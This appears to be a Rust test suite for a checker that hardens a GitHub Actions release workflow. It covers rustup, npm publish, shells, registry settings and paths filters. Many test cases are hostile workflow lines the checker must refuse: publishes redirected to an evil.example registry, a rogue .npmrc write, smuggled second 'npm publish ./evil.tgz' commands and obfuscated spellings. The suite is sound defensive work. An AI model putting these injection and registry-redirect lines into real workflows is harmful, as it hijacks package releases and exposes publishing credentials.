// 17. rustup runs only as release.yml's exact lines.

const TOOLCHAIN: &str = r#""$(sed -n 's/^channel = "\(.*\)"$/\1/p' rust-toolchain.toml)""#;
const RUSTUP_PROBLEM: &str = "build: a line invoking rustup isn't one of the allowed lines: ";

/// good.yml with build's rustup line replaced by `line`.
fn rustup_running(line: &str) -> String {
    broken(
        &format!(
            "      - run: rustup toolchain install {TOOLCHAIN} --profile minimal --no-self-update\n"
        ),
        &format!("      - run: |\n          {line}\n"),
    )
}

#[test]
fn every_other_line_invoking_rustup_is_refused() {
    let install = format!("rustup toolchain install {TOOLCHAIN} --profile minimal");
    let cases = [
        // Each self-updates rustup (rustup 1.29.3).
        install.clone(),
        "rustup install 1.99.1".to_owned(),
        "rustup add 1.99.1".to_owned(),
        "rustup toolchain add 1.99.1".to_owned(),
        "rustup toolchain update 1.99.1".to_owned(),
        "rustup update".to_owned(),
        "rustup update 1.99.1".to_owned(),
        "rustup up".to_owned(),
        "rustup upgrade".to_owned(),
        "rustup self update".to_owned(),
        format!("rustup -q toolchain install {TOOLCHAIN} --profile minimal --no-self-update"),
        format!(
            "rustup --verbose toolchain install {TOOLCHAIN} --profile minimal --no-self-update"
        ),
        format!("rustup +1.99.1 toolchain install {TOOLCHAIN} --profile minimal --no-self-update"),
        // The flag where rustup doesn't get it.
        format!("{install} # --no-self-update"),
        format!("{install} & echo --no-self-update"),
        // rustup by path or spelling.
        format!("\"$HOME/.cargo/bin/rustup\" toolchain install {TOOLCHAIN} --profile minimal"),
        "ru\\stup update".to_owned(),
        "RUSTUP update".to_owned(),
        // A toolchain not from rust-toolchain.toml, and other subcommands.
        "rustup toolchain install 1.99.1 --profile minimal --no-self-update".to_owned(),
        "rustup default stable".to_owned(),
        "rustup set auto-self-update enable".to_owned(),
        format!(
            "rustup toolchain install {TOOLCHAIN} --profile minimal --no-self-update && rustup update"
        ),
        "rustup target add aarch64-unknown-linux-gnu --toolchain nightly".to_owned(),
        // continued: a word split as bash joins it, and an allowed line
        // continued with no space, which bash joins into one word
        "rust\\\n          up update".to_owned(),
        format!(
            "rustup toolchain install {TOOLCHAIN} --profile minimal\\\n          --no-self-update"
        ),
        // No step runs these today (rb-sys-dock's target add is matrix text).
        "rustup target add aarch64-unknown-linux-gnu".to_owned(),
        "rustup component add rustfmt clippy".to_owned(),
        "rustup component add --toolchain nightly rustfmt".to_owned(),
    ];
    for line in &cases {
        // The block's indent goes with YAML, and the check shows a
        // continuation as `\ `.
        let shown = line.replace("\\\n          ", "\\ ");
        assert_refused(
            &check(&rustup_running(line)),
            &format!("{RUSTUP_PROBLEM}{shown}"),
        );
    }
}

#[test]
fn the_allowed_rustup_lines_pass() {
    for line in [
        format!("rustup toolchain install {TOOLCHAIN} --profile minimal --no-self-update"),
        format!(
            "rustup toolchain install {TOOLCHAIN} --profile minimal --component rustfmt,clippy --no-self-update"
        ),
    ] {
        assert_passes(&check(&rustup_running(&line)), 6);
    }
}

#[test]
fn a_line_invoking_rustup_in_an_actions_input_is_refused() {
    let out = check(&broken(
        "          install_args: --locked\n",
        "          install_args: --locked rustup update\n",
    ));
    assert_refused(&out, &format!("{RUSTUP_PROBLEM}--locked rustup update"));
}

// 13. Every run step's shell is bash -eo pipefail (GitHub's `shell: bash`);
// the default, bash -e, lets a failing command before a pipe pass.

#[test]
fn a_workflow_without_a_bash_default_shell_is_refused() {
    let out = check(&broken("defaults:\n  run:\n    shell: bash\n\n", ""));
    assert_refused(
        &out,
        "the workflow needs defaults: run: shell: bash, which runs with pipefail",
    );
}

#[test]
fn a_step_with_another_shell_is_refused() {
    let out = check(&broken(
        "      - run: echo checked",
        "      - run: echo checked\n        shell: sh",
    ));
    assert_refused(&out, "artifact-check: a step's shell is sh, not bash");
}

#[test]
fn a_job_with_another_default_shell_is_refused() {
    let out = check(&broken(
        "    runs-on: macos-latest\n    steps:\n      - run: echo checked",
        "    runs-on: macos-latest\n    defaults:\n      run:\n        shell: sh\n    steps:\n      - run: echo checked",
    ));
    assert_refused(&out, "artifact-check: its default shell is sh, not bash");
}

// 10. Nothing redirects a registry.

#[test]
fn rubygems_host_is_refused() {
    let out = check(&broken(
        "      - run: gem push --host https://rubygems.org a.gem",
        "      - run: gem push --host https://rubygems.org a.gem\n        env:\n          RUBYGEMS_HOST: https://example.com",
    ));
    assert_refused(
        &out,
        "the workflow names RUBYGEMS_HOST, which redirects a registry",
    );
}

#[test]
fn a_cargo_registries_variable_is_refused() {
    let out = check(&broken(
        "\njobs:\n",
        "\nenv:\n  CARGO_REGISTRIES_MINE_INDEX: https://example.com\n\njobs:\n",
    ));
    assert_refused(
        &out,
        "the workflow names CARGO_REGISTRIES_, which redirects a registry",
    );
}

/// The good fixture, checked in a repo that tracks `file`.
fn check_tracking(file: &str) -> Output {
    let repo = repo();
    let path = repo.path().join(file);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(&path, "registry=https://example.com/\n").unwrap();
    let add = output_within(
        Command::new("git")
            .args(["add", file])
            .current_dir(repo.path()),
    );
    assert!(add.status.success(), "{}", text(&add));
    check_in(&good(), repo.path())
}

#[test]
fn a_tracked_npmrc_is_refused() {
    assert_refused(
        &check_tracking("bindings/node/.npmrc"),
        "the repo tracks bindings/node/.npmrc",
    );
}

#[test]
fn a_tracked_cargo_config_is_refused() {
    assert_refused(
        &check_tracking(".cargo/config.toml"),
        "the repo tracks .cargo/config.toml",
    );
}

// 11. npm publish runs only as release.yml's two exact lines; gem push names
// its registry.

const DRY_RUN: &str = "scripts/release/publish-if-missing npm \"$name\" \"$VERSION\" -- npm publish \"./dist/$stem.tgz\" --dry-run --access public --ignore-scripts --registry https://registry.npmjs.org/";
/// The dry run before it asked the registry: refused once a version is
/// published, so every dry run after a release was red.
const BARE_DRY_RUN: &str = "npm publish \"./dist/$stem.tgz\" --dry-run --access public --ignore-scripts --registry https://registry.npmjs.org/";
const PUBLISH: &str = "scripts/release/publish-if-missing npm \"$name\" \"$VERSION\" -- npm publish \"./dist/$stem.tgz\" --access public --ignore-scripts --registry https://registry.npmjs.org/";
const NOT_ALLOWED: &str = "a line mentioning npm publish isn't one of the allowed lines: ";

/// Refused for a line mentioning npm publish that isn't allowed: with the
/// publish line gone, the workflow also publishes no npm package.
#[track_caller]
fn assert_not_allowed(out: &Output, job: &str) {
    assert_eq!(out.status.code(), Some(1), "{}", text(out));
    let stderr = String::from_utf8_lossy(&out.stderr);
    let problem = format!("workflow-check: {job}: {NOT_ALLOWED}");
    assert!(stderr.lines().any(|l| l.starts_with(&problem)), "{stderr}");
    let other = "workflow-check: no npm publish: the workflow publishes no npm package";
    assert!(
        stderr
            .lines()
            .all(|l| l.starts_with(&problem) || l == other),
        "{stderr}"
    );
}

/// good.yml with publish-npm's publish line replaced by `line`.
fn publishing(line: &str) -> String {
    broken(
        &format!("          {PUBLISH}\n"),
        &format!("          {line}\n"),
    )
}

#[test]
fn every_other_line_mentioning_npm_publish_is_refused() {
    let evil = "https://evil.example/";
    let cases = [
        // npm reads words after a redirection, and a comment hides flags.
        format!("{PUBLISH} 2>/dev/null --workspaces"),
        format!("{PUBLISH} >log --registry {evil}"),
        PUBLISH.replace(" --ignore-scripts --registry https://registry.npmjs.org/", " # --ignore-scripts --registry https://registry.npmjs.org/"),
        // npm takes the last --registry; a value flag gives way to a flag.
        format!("{PUBLISH} --registry {evil}"),
        format!("{PUBLISH} --registry={evil}"),
        PUBLISH.replace("--access public", &format!("--access --@techycorp:registry={evil}")),
        PUBLISH.replace("--access public", "--access public --workspaces"),
        // A second publish on the line, read or not.
        format!("{PUBLISH}; (npm publish ./evil.tgz)"),
        format!("{PUBLISH} && echo $(npm publish ./evil.tgz)"),
        format!("{PUBLISH}; bash -c 'npm publish ./evil.tgz'"),
        format!("{PUBLISH}; \\npm publish ./evil.tgz"),
        format!("{DRY_RUN} && {PUBLISH}"),
        format!("{PUBLISH}; echo --dry-run"),
        // Spellings of npm and publish.
        "n\\pm publish ./dist/a.tgz".to_owned(),
        "np''m publish ./dist/a.tgz".to_owned(),
        "\"np\"m publish ./dist/a.tgz".to_owned(),
        "npm pub''lish ./dist/a.tgz".to_owned(),
        "npm pub\\lish ./dist/a.tgz".to_owned(),
        "NPM publish ./dist/a.tgz".to_owned(),
        // bash joins a word split by a continuation
        "npm publ\\\n          ish ./dist/evil.tgz".to_owned(),
        "n\\\n          pm publish ./dist/evil.tgz".to_owned(),
        "/usr/bin/npm publish \"./dist/$stem.tgz\" --access public --ignore-scripts --registry https://registry.npmjs.org/".to_owned(),
        "npx npm@11.20.0 publish \"./dist/$stem.tgz\" --access public --ignore-scripts --registry https://registry.npmjs.org/".to_owned(),
        // Something before or after the allowed line.
        format!("X=1 {PUBLISH}"),
        format!("env X=1 {PUBLISH}"),
        format!("{PUBLISH} --dry-run"),
        format!("{PUBLISH} &"),
    ];
    for line in &cases {
        let out = check(&publishing(line));
        assert_not_allowed(&out, "publish-npm");
    }
}

/// good.yml's build job runs the dry-run line, which asks the registry
/// first; it passes in any job.
#[test]
fn the_dry_run_line_that_asks_the_registry_first_passes() {
    assert!(good().contains(&format!("        run: {DRY_RUN}\n")));
    assert_passes(&check(&good()), 6);
}

#[test]
fn the_dry_run_line_that_doesnt_ask_the_registry_is_refused() {
    let out = check(&broken(
        &format!("        run: {DRY_RUN}\n"),
        &format!("        run: {BARE_DRY_RUN}\n"),
    ));
    assert_not_allowed(&out, "build");
}

#[test]
fn an_allowed_line_split_by_a_continuation_is_refused() {
    let (head, tail) = PUBLISH.split_at(PUBLISH.find(" --registry").unwrap());
    let out = check(&publishing(&format!(
        "{head} \\\n          {}",
        tail.trim_start()
    )));
    assert_not_allowed(&out, "publish-npm");
}

#[test]
fn an_allowed_line_continued_with_no_space_is_refused() {
    // bash joins `--ignore-scripts\<newline>--registry` into one word.
    let (head, tail) = PUBLISH.split_at(PUBLISH.find(" --registry").unwrap());
    let out = check(&publishing(&format!(
        "{head}\\\n          {}",
        tail.trim_start()
    )));
    assert_not_allowed(&out, "publish-npm");
}

#[test]
fn a_continuation_before_an_allowed_line_is_refused() {
    let out = check(&publishing(&format!("X=1 \\\n          {PUBLISH}")));
    assert_not_allowed(&out, "publish-npm");
}

#[test]
fn a_line_mentioning_npm_publish_in_an_actions_input_is_refused() {
    let out = check(&broken(
        "        with:\n          package-manager-cache: false\n",
        "        with:\n          package-manager-cache: false\n          script: npm publish ./evil.tgz\n",
    ));
    assert_refused(
        &out,
        &format!("publish-npm: {NOT_ALLOWED}npm publish ./evil.tgz"),
    );
}

#[test]
fn the_publish_line_outside_publish_npm_is_refused() {
    let out = check(&broken(
        &format!("      - name: Build\n        run: {DRY_RUN}\n"),
        &format!("      - name: Build\n        run: {PUBLISH}\n"),
    ));
    assert_not_allowed(&out, "build");
}

#[test]
fn a_workflow_without_the_publish_line_is_refused() {
    let out = check(&publishing("echo nothing"));
    assert_refused(
        &out,
        "no npm publish: the workflow publishes no npm package",
    );
}

#[test]
fn the_publish_line_is_a_credential_step() {
    let out = check(&publishing(&format!(
        "{PUBLISH}\n      - run: npm install left-pad"
    )));
    assert_refused(
        &out,
        "publish-npm installs after its credential step: npm install left-pad",
    );
}

#[test]
fn the_dry_run_line_is_no_credential_step() {
    let out = check(&publishing(&format!(
        "{DRY_RUN}\n      - run: npm install --ignore-scripts left-pad\n      - run: |\n          {PUBLISH}"
    )));
    assert_passes(&out, 6);
}

#[test]
fn npm_config_in_any_case_and_form_is_refused() {
    for (from, to) in [
        (
            "      - name: Publish\n",
            "      - name: Publish\n        env:\n          npm_config_userconfig: /tmp/x\n",
        ),
        (
            "\njobs:\n",
            "\nenv:\n  NPM_CONFIG_REGISTRY: https://example.com\n\njobs:\n",
        ),
        (
            &format!("          {PUBLISH}\n"),
            &format!(
                "          echo 'npm_config_@techycorp:registry=https://evil.example/' >> \"$GITHUB_STEP_SUMMARY\"\n          {PUBLISH}\n"
            ),
        ),
    ] {
        assert_refused(
            &check(&broken(from, to)),
            "the workflow names NPM_CONFIG_, which redirects a registry",
        );
    }
}

#[test]
fn an_npmrc_named_in_the_workflow_is_refused() {
    let out = check(&publishing(&format!(
        "echo registry=https://evil.example/ > ~/.npmrc\n          {PUBLISH}"
    )));
    assert_refused(
        &out,
        "the workflow names .npmrc, which redirects a registry",
    );
}

#[test]
fn an_environment_write_in_a_job_that_publishes_to_npm_is_refused() {
    for file in ["GITHUB_ENV", "GITHUB_PATH"] {
        let out = check(&publishing(&format!(
            "echo x >> \"${file}\"\n          {PUBLISH}"
        )));
        assert_refused(
            &out,
            &format!("publish-npm: run text names ${file} in a job that runs npm publish"),
        );
        let out = check(&broken(
            &format!("      - name: Build\n        run: {DRY_RUN}\n"),
            &format!(
                "      - name: Build\n        run: |\n          echo x >> \"${file}\"\n          {DRY_RUN}\n"
            ),
        ));
        assert_refused(
            &out,
            &format!("build: run text names ${file} in a job that runs npm publish"),
        );
    }
}

#[test]
fn an_environment_write_in_a_job_without_npm_publish_passes() {
    let out = check(&broken(
        "      - run: echo checked\n",
        "      - run: echo x >> \"$GITHUB_ENV\"\n",
    ));
    assert_passes(&out, 6);
}

#[test]
fn gem_push_without_its_host_is_refused() {
    let out = check(&broken(
        "gem push --host https://rubygems.org a.gem",
        "gem push a.gem",
    ));
    assert_refused(
        &out,
        "publish-rubygems: gem push without --host https://rubygems.org",
    );
}

// 18. Every mise-action that installs does so with --locked.

const LOCKED_PROBLEM: &str =
    "build: jdx/mise-action needs install_args with --locked, or install: false";
const LOCKED_LINE: &str = "          install_args: --locked\n";

#[test]
fn mise_action_installing_without_locked_is_refused() {
    for args in [
        "",
        "          install_args: bun\n",
        "          install_args: bun--locked\n",
    ] {
        let out = check(&broken(LOCKED_LINE, args));
        assert_refused(&out, LOCKED_PROBLEM);
    }
}

#[test]
fn mise_action_with_locked_tools_or_installing_nothing_passes() {
    for args in [
        "          install_args: --locked bun node\n",
        "          install: false\n",
    ] {
        assert_passes(&check(&broken(LOCKED_LINE, args)), 6);
    }
}

// 9. The concurrency group holds the ref, so no other ref's run (a pull
// request's, whose cancel-in-progress is true) shares a tag run's group.

#[test]
fn a_concurrency_group_without_the_ref_is_refused() {
    let out = check(&broken(
        "  group: release-${{ github.ref }}\n",
        "  group: release\n",
    ));
    assert_refused(
        &out,
        "the concurrency group must be exactly release-${{ github.ref }}",
    );
}

// 19. A pull request runs the dry run unless it changes only what the
// release never reads (docs/decisions/0005): (a) the paths filter is `**`,
// then drops and re-included paths, in scripts/release/trigger.ts's forms;
// (b) it drops no file the release reaches; (c) nor one the release names
// (docs aside); (d) the triggers are a push of v* tags, a dispatch and that
// pull request, unfiltered but for its paths; (e) it keeps every file in a
// dir whose files ship, Markdown included, and the npm package root's
// copying, license and licence files, but not a README a packaging file
// names.

const DROP_DOCS: &str = "      - \"!docs/**\"\n";
const ECHO_CHECKED: &str = "      - run: echo checked\n";

/// `text` with `from`, which must occur exactly once, replaced by `to`.
fn edited(text: &str, from: &str, to: &str) -> String {
    assert_eq!(
        text.matches(from).count(),
        1,
        "the text holds {from:?} once"
    );
    text.replacen(from, to, 1)
}

/// good.yml with artifact-check's step running `run` and `drops` added to
/// the paths filter.
fn with_run_and_drops(run: &str, drops: &[&str]) -> String {
    let extra: String = drops.iter().map(|d| format!("      - \"{d}\"\n")).collect();
    let text = edited(&good(), ECHO_CHECKED, &format!("      - run: {run}\n"));
    edited(&text, DROP_DOCS, &format!("{DROP_DOCS}{extra}"))
}

/// A git repo tracking `files`, each written with its text.
fn repo_with(files: &[(&str, &str)]) -> tempfile::TempDir {
    let dir = repo();
    for (file, body) in files {
        write_exec(&dir.path().join(file), body);
    }
    let add = output_within(
        Command::new("git")
            .args(["add", "-A"])
            .current_dir(dir.path()),
    );
    assert!(add.status.success(), "{}", text(&add));
    dir
}

#[test]
fn a_paths_filter_not_starting_with_everything_is_refused() {
    let out = check(&broken(
        "      - \"**\"\n",
        "      - \"crates/**\"\n      - \"src/**\"\n      - \"bindings/**\"\n",
    ));
    assert_refused(&out, "the pull_request paths filter must start with \"**\"");
}

#[test]
fn a_paths_pattern_outside_the_forms_is_refused() {
    let out = check(&broken(DROP_DOCS, "      - \"!docs/*\"\n"));
    assert_refused(&out, "the paths pattern \"!docs/*\" isn't one of");
}

#[test]
fn a_pull_request_without_a_paths_filter_is_refused() {
    let out = check(&broken(
        "  pull_request:\n    paths:\n      - \"**\"\n      - \"!docs/**\"\n",
        "  pull_request:\n",
    ));
    assert_refused(&out, "the pull_request trigger needs a paths list");
}

#[test]
fn dropping_a_script_the_release_runs_is_refused() {
    let repo = repo_with(&[("scripts/build-x", "#!/bin/sh\necho built\n")]);
    let out = check_in(
        &with_run_and_drops("scripts/build-x", &["!scripts/build-x"]),
        repo.path(),
    );
    assert_refused(
        &out,
        "the release reaches scripts/build-x, which the pull_request paths filter drops",
    );
}

#[test]
fn dropping_a_file_a_reached_script_imports_is_refused() {
    let repo = repo_with(&[
        (
            "scripts/release/x.ts",
            "import { a } from \"../helper.mjs\";\nconsole.log(a);\n",
        ),
        ("scripts/helper.mjs", "export const a = 1;\n"),
    ]);
    let out = check_in(
        &with_run_and_drops("scripts/release/x.ts", &["!scripts/helper.mjs"]),
        repo.path(),
    );
    assert_refused(
        &out,
        "the release reaches scripts/helper.mjs, which the pull_request paths filter drops",
    );
}

/// The gem's build runs extconf.rb through rake, not through the workflow's
/// text: a build tool's entry point is read wherever it is.
#[test]
fn dropping_a_file_a_build_tool_entry_point_runs_is_refused() {
    let repo = repo_with(&[
        (
            "bindings/ruby/ext/nmax/extconf.rb",
            "flags = `#{File.expand_path(\"../../../../scripts/remap-x\", __dir__)}`\n",
        ),
        ("scripts/remap-x", "#!/bin/sh\necho flags\n"),
    ]);
    let out = check_in(
        &with_run_and_drops("echo built", &["!scripts/remap-x"]),
        repo.path(),
    );
    assert_refused(
        &out,
        "the release reaches scripts/remap-x, which the pull_request paths filter drops",
    );
}

#[test]
fn dropping_a_file_the_release_names_is_refused() {
    let repo = repo_with(&[("tests/data.txt", "data\n")]);
    let out = check_in(
        &with_run_and_drops("cat tests/data.txt", &["!tests/**"]),
        repo.path(),
    );
    assert_refused(
        &out,
        "the release names tests/data.txt, which the pull_request paths filter drops",
    );
}

/// Docs are dropped whoever names them (ADR 0005): a reached script's
/// comment pointing at one is no reason to run the dry run for it.
#[test]
fn a_doc_the_release_names_may_be_dropped() {
    let repo = repo_with(&[
        (
            "scripts/build-x",
            "#!/bin/sh\n# See docs/releasing.md.\necho built\n",
        ),
        ("docs/releasing.md", "# Releasing\n"),
    ]);
    assert_passes(
        &check_in(&with_run_and_drops("scripts/build-x", &[]), repo.path()),
        6,
    );
}

/// The dirs whose files ship, each kept again after `!**.md` by `<dir>**`.
const SHIPPED_DIRS: [&str; 6] = [
    "crates/",
    "src/",
    "bindings/python/src/nmax/",
    "bindings/node/ts/dist/",
    "bindings/node/npm/",
    "bindings/ruby/exe/",
];

/// The npm package root's copying, license and licence files with `.md`, in
/// every letter case, kept again after `!**.md`.
const NPM_ROOT_GLOBS: [&str; 2] = [
    "bindings/node/[Cc][Oo][Pp][Yy][Ii][Nn][Gg]*.md",
    "bindings/node/[Ll][Ii][Cc][Ee][Nn][CcSs][Ee]*.md",
];

/// `!**.md`, then `kept`, in good.yml's paths filter.
fn markdown_dropped_but(kept: &[String]) -> String {
    let drops: Vec<&str> = ["!**.md"]
        .into_iter()
        .chain(kept.iter().map(String::as_str))
        .collect();
    with_run_and_drops("echo built", &drops)
}

/// Markdown is a doc except where it ships: in a dir whose files ship, and
/// the npm package root's copying, license and licence files, which npm
/// packs whatever `files` says, in any letter case (npm-packlist's
/// `/license{,.*[^~$]}` and the like, matched `nocase`). `!**.md` with every
/// such dir and file but one kept again drops that one: a new `.md` in the
/// dir, or the root's files, named by the first letter case dropped (all
/// lowercase).
#[test]
fn dropping_markdown_that_ships_is_refused() {
    let dirs = SHIPPED_DIRS
        .iter()
        .map(|d| (format!("{d}**"), format!("a new .md in {d}")));
    let npm_root = NPM_ROOT_GLOBS
        .iter()
        .zip(["copying", "license"])
        .map(|(g, f)| (g.to_string(), format!("bindings/node/{f}.md")));
    let entries: Vec<(String, String)> = dirs.chain(npm_root).collect();
    for (entry, dropped) in &entries {
        let kept: Vec<String> = entries
            .iter()
            .filter(|(e, _)| e != entry)
            .map(|(e, _)| e.clone())
            .collect();
        let out = check(&markdown_dropped_but(&kept));
        let problem = format!("the pull_request paths filter drops {dropped}, which ships");
        assert_refused(&out, &problem);
    }
    let all: Vec<String> = entries.into_iter().map(|(e, _)| e).collect();
    assert_passes(&check(&markdown_dropped_but(&all)), 6);
}

/// Keeping the npm root's files in one letter case only drops the others,
/// which npm packs just the same.
#[test]
fn keeping_the_npm_roots_markdown_in_one_letter_case_is_refused() {
    let kept: Vec<String> = SHIPPED_DIRS
        .iter()
        .map(|d| format!("{d}**"))
        .chain(["COPYING.md", "LICENSE.md", "LICENCE.md"].map(|f| format!("bindings/node/{f}")))
        .collect();
    let out = check(&markdown_dropped_but(&kept));
    assert_refused(
        &out,
        "the pull_request paths filter drops bindings/node/copying.md, which ships",
    );
}

/// A tracked file npm packs at its package root whatever `files` says ships
/// like one in a shipped dir.
#[test]
fn dropping_the_npm_roots_tracked_license_is_refused() {
    let repo = repo_with(&[("bindings/node/LICENSE", "MIT\n")]);
    let out = check_in(
        &with_run_and_drops("echo built", &["!bindings/node/LICENSE"]),
        repo.path(),
    );
    assert_refused(
        &out,
        "the pull_request paths filter drops bindings/node/LICENSE, which ships",
    );
}

#[test]
fn dropping_a_tracked_file_in_a_shipped_dir_is_refused() {
    let repo = repo_with(&[("bindings/ruby/exe/notes.txt", "notes\n")]);
    let out = check_in(
        &with_run_and_drops("echo built", &["!bindings/ruby/exe/notes.txt"]),
        repo.path(),
    );
    assert_refused(
        &out,
        "the pull_request paths filter drops bindings/ruby/exe/notes.txt, which ships",
    );
}

/// A README a packaging file names may be dropped though its dir ships
/// (ADR 0005): scripts/readme-check, run on every pull request, refuses its
/// removal, and its content changes no shipped file list. The exemption is
/// the READMEs `scripts/readme-check --list` prints.
#[test]
fn dropping_a_readme_a_package_names_in_a_shipped_dir_passes() {
    let repo = repo_with(&[
        (
            "crates/x/Cargo.toml",
            "[package]\nname = \"x\"\nreadme = \"README.md\"\n",
        ),
        ("crates/x/README.md", "# x\n"),
    ]);
    assert_passes(
        &check_in(
            &with_run_and_drops("echo built", &["!crates/x/README.md"]),
            repo.path(),
        ),
        6,
    );
}

/// A README no packaging file names is not exempt: it ships with its dir like any
/// other file there.
#[test]
fn dropping_a_readme_no_package_names_in_a_shipped_dir_is_refused() {
    let repo = repo_with(&[
        ("crates/x/Cargo.toml", "[package]\nname = \"x\"\n"),
        ("crates/x/README.md", "# x\n"),
    ]);
    let out = check_in(
        &with_run_and_drops("echo built", &["!crates/x/README.md"]),
        repo.path(),
    );
    assert_refused(
        &out,
        "the pull_request paths filter drops crates/x/README.md, which ships",
    );
}

/// Rule 19 (e) can't tell which READMEs are exempt when
/// `scripts/readme-check --list` fails in --repo, as with a tracked
/// packaging file gone from the working tree: that is usage, exit 2.
#[test]
fn a_failing_readme_list_exits_2() {
    let repo = repo_with(&[(
        "crates/x/Cargo.toml",
        "[package]\nname = \"x\"\nreadme = \"README.md\"\n",
    )]);
    std::fs::remove_file(repo.path().join("crates/x/Cargo.toml")).unwrap();
    let out = check_in(&good(), repo.path());
    assert_eq!(out.status.code(), Some(2), "{}", text(&out));
    assert!(
        String::from_utf8_lossy(&out.stderr).contains("scripts/readme-check --list failed"),
        "{}",
        text(&out)
    );
}

#[test]
fn a_push_to_a_branch_is_refused() {
    let out = check(&broken(
        "    tags: [\"v*\"]\n",
        "    tags: [\"v*\"]\n    branches: [master]\n",
    ));
    assert_refused(&out, "the push trigger must be exactly tags: [\"v*\"]");
}

#[test]
fn a_paths_filter_on_the_tag_push_is_refused() {
    let out = check(&broken(
        "    tags: [\"v*\"]\n",
        "    tags: [\"v*\"]\n    paths: [\"src/**\"]\n",
    ));
    assert_refused(&out, "the push trigger must be exactly tags: [\"v*\"]");
}

#[test]
fn a_dispatch_with_inputs_is_refused() {
    let out = check(&broken(
        "  workflow_dispatch:\n",
        "  workflow_dispatch:\n    inputs:\n      skip:\n        type: string\n",
    ));
    assert_refused(&out, "workflow_dispatch must be bare, with no inputs");
}

#[test]
fn a_pull_request_filtered_by_branch_is_refused() {
    let out = check(&broken(
        "  pull_request:\n",
        "  pull_request:\n    branches: [master]\n",
    ));
    assert_refused(
        &out,
        "the pull_request trigger must have only its paths filter, not branches",
    );
}

#[test]
fn another_trigger_is_refused() {
    let out = check(&broken(
        "  workflow_dispatch:\n",
        "  workflow_dispatch:\n  pull_request_target:\n",
    ));
    assert_refused(
        &out,
        "the triggers must be exactly push, workflow_dispatch and pull_request",
    );
}
